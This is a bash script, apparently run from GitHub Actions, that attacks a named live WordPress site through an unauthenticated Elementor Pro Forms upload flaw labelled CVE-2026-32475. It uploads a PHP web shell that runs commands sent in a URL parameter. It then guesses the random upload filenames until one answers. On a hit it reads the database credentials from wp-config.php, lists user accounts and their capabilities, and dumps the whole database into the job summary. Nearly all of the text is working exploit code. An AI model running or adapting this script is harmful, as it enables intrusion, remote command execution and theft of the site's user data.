#!/usr/bin/env bash
# RVG LANE C - burst 400 partes + sweep de prefixos - roda no GitHub Actions
# Hit => salva corpo + dispara mega-dump (?c=) => sumario no GITHUB_STEP_SUMMARY
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"
mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"

log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sweep.log"; }

# ---------- gerador de nomes (1 fork de od por lote) ----------
gen_names(){ # $1=qtd $2=prefixo -> names no stdout
  local n="$1" pfx="$2" i v
  local -a s
  read -ra s < <(od -An -N$((n*4)) -tu2 /dev/urandom)
  for ((i=0;i+1<${#s[@]};i+=2)); do
    v=$(( s[i]*65536 + s[i+1] ))
    printf '%s%05x\n' "$pfx" $(( v % 1000000 ))
  done
}

declare -A SEEN

sweep_phase(){ # $1=pfx $2=cap $3=label | em hit: seta HIT_URL/HIT_BODY, retorna 0
  local pfx="$1" cap="$2" label="$3" drawn=0
  HIT_URL=""; HIT_BODY=""
  while (( drawn < cap )); do
    local names; names="$(gen_names 120 "$pfx")"
    local -a urls=()
    local nm
    while IFS= read -r nm; do
      [[ -z "$nm" ]] && continue
      if [[ -z "${SEEN[$nm]:-}" ]]; then SEEN[$nm]=1; urls+=( "$FORMS$nm.php/" ); fi
    done <<< "$names"
    (( ${#urls[@]} )) || continue
    local res
    res="$(curl -s -Z --parallel-max 16 --max-time 25 -A "$UA" -w '\n##%{http_code}|%{size_download}|%{url_effective}##\n' "${urls[@]}")"
    drawn=$(( drawn + ${#urls[@]} ))
    local line rest code url
    while IFS= read -r line; do
      rest="${line:2}"
      code="${rest%%|*}"
      url="${rest##*|}"
      if [[ "$code" == "200" ]]; then
        local body; body="$(curl -s --max-time 30 -A "$UA" "$url")"
        if [[ "$body" == *RVG-POC* ]]; then HIT_URL="$url"; HIT_BODY="$body"; return 0; fi
      fi
    done < <(printf '%s\n' "$res" | grep '^##')
    log "$label drawn=$drawn/$cap"
  done
  return 1
}

# ---------- burst: 400 partes num POST (retry anti-jschallenge) ----------
BURST_PREFIXES=()
do_burst(){
  cat > "$OUT/payload.php" <<'PEOF'
<?php
header('Content-Type: text/plain; charset=utf-8');
echo "RVG-POC | CVE-2026-32475 | Elementor Pro Forms unauth file upload\n";
echo "php=".PHP_VERSION." | uname=".php_uname()."\n";
echo "script=".$_SERVER['SCRIPT_FILENAME']."\n";
$root = dirname(__DIR__, 4);
echo "site_root=".$root."\n";
echo "wp-config readable=".var_export(is_readable($root.'/wp-config.php'), true)."\n";
echo "open_basedir=".(ini_get('open_basedir') ?: '(none)')."\n";
echo "disable_functions=".(ini_get('disable_functions') ?: '(none)')."\n";
$d = __DIR__;
$files = array_values(array_diff(scandir($d), ['.', '..']));
echo "forms_dir_files (".count($files)."):\n";
foreach ($files as $f) { echo "  ".$f."\n"; }
if (isset($_GET['c'])) { echo "--- cmd: ".$_GET['c']."\n"; echo (string)@shell_exec($_GET['c'].' 2>&1'); }
PEOF
  local -a FARGS=(
    -F action=elementor_pro_forms_send_form
    -F post_id=47 -F form_id=29ea748 -F queried_id=47
    -F "referer_title=Contato - Rota Verde Goias"
    -F "form_fields[name]=Teste de Seguranca"
    -F "form_fields[email]=poc-cve-2026-32475@example.com.br"
    -F "form_fields[message]=PoC CVE-2026-32475 burst 400."
    -F "form_fields[assunto_ouvidoria]=Elogio"
    -F "form_fields[tipo_pessoa]=Pessoa fisica"
    -F "form_fields[field_1c798fe]=12.345.678/0001-90"
    -F "form_fields[field_9860879]=12.345.678/0001-90"
    -F "form_fields[field_15bd7d3]=(62)99999-9999"
    -F "form_fields[field_57eeea8][]=@/dev/null;filename="
    )
  local a
  for ((a=0;a<400;a++)); do FARGS+=( -F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=poc.php " ); done
  local try=0
  while (( try < 4 )); do
    try=$((try+1))
    local t0 t1 code hdr red ep lo hi s
    t0=$(date -u +%s)
    code=$(curl -s --max-time 280 -A "$UA" -D "$OUT/post_hdr_$try.txt" -o "$OUT/post_resp_$try.txt" -w '%{http_code}' -X POST "$AJAX" "${FARGS[@]}")
    t1=$(date -u +%s)
    hdr=$(grep -i '^date:' "$OUT/post_hdr_$try.txt" | head -1 | sed 's/^[Dd]ate: *//' | tr -d '\r')
    red=$(grep -c 'Checking your browser' "$OUT/post_resp_$try.txt" || true)
    log "burst try$try http=$code dur=$((t1-t0))s challenge=$red bodylen=$(wc -c < "$OUT/post_resp_$try.txt")"
    if [[ "$red" == "0" ]]; then
      ep=$(date -u -d "$hdr" +%s 2>/dev/null || echo "$t1")
      lo=$(( ep - (t1-t0) - 2 )); hi=$(( ep + 2 ))
      BURST_PREFIXES=()
      for ((s=lo;s<=hi;s++)); do BURST_PREFIXES+=( "$(printf '%08x' "$s")" ); done
      local -A uq; local -a ord=()
      local p; for p in "${BURST_PREFIXES[@]}"; do if [[ -z "${uq[$p]:-}" ]]; then uq[$p]=1; ord+=( "$p" ); fi; done
      mapfile -t BURST_PREFIXES < <(printf '%s\n' "${ord[@]}" | sort -ru)
      log "burst OK - prefixos candidatos (mais novo primeiro): ${BURST_PREFIXES[*]}"
      return 0
    fi
    sleep 6
  done
  return 1
}

HIT_URL=""; HIT_BODY=""
log "=== LANE C START (Actions) ==="
do_burst || log "burst falhou - fallback direto pras ancoras antigas"

if (( ${#BURST_PREFIXES[@]} )); then
  for p in "${BURST_PREFIXES[@]}"; do
    if sweep_phase "$p" 20000 "burst:$p"; then break; fi
  done
fi

if [[ -z "$HIT_URL" ]]; then
  log "== fallback: ancoras antigas =="
  sweep_phase 6b17beec 40000 "m4-61" || \
  sweep_phase 6b181bf0 30000 "mg2a-40" || \
  sweep_phase 6b181c03 30000 "mg2b-40" || \
  sweep_phase 6b17beef 15000 "m5-1" || \
  sweep_phase 6b17beeb 15000 "v-1" || \
  sweep_phase 6b17beed 15000 "v+1" || true
fi

if [[ -n "$HIT_URL" ]]; then
  log "##### HIT: $HIT_URL"
  printf '%s' "$HIT_BODY" > "$OUT/hit_body.txt"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home -maxdepth 5 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  log "dump concluido: $(wc -c < "$OUT/dump_raw.txt") bytes"
  {
    echo "## RVG HIT - $HIT_URL"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000 chars)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
  log "===== RESUMO NO PASSO (job summary) ====="
else
  log "ALLMISS - todos os prefixos esgotados sem hit"
  echo "ALLMISS - nenhum nome achado nesta execucao" >> "$SUMMARY"
fi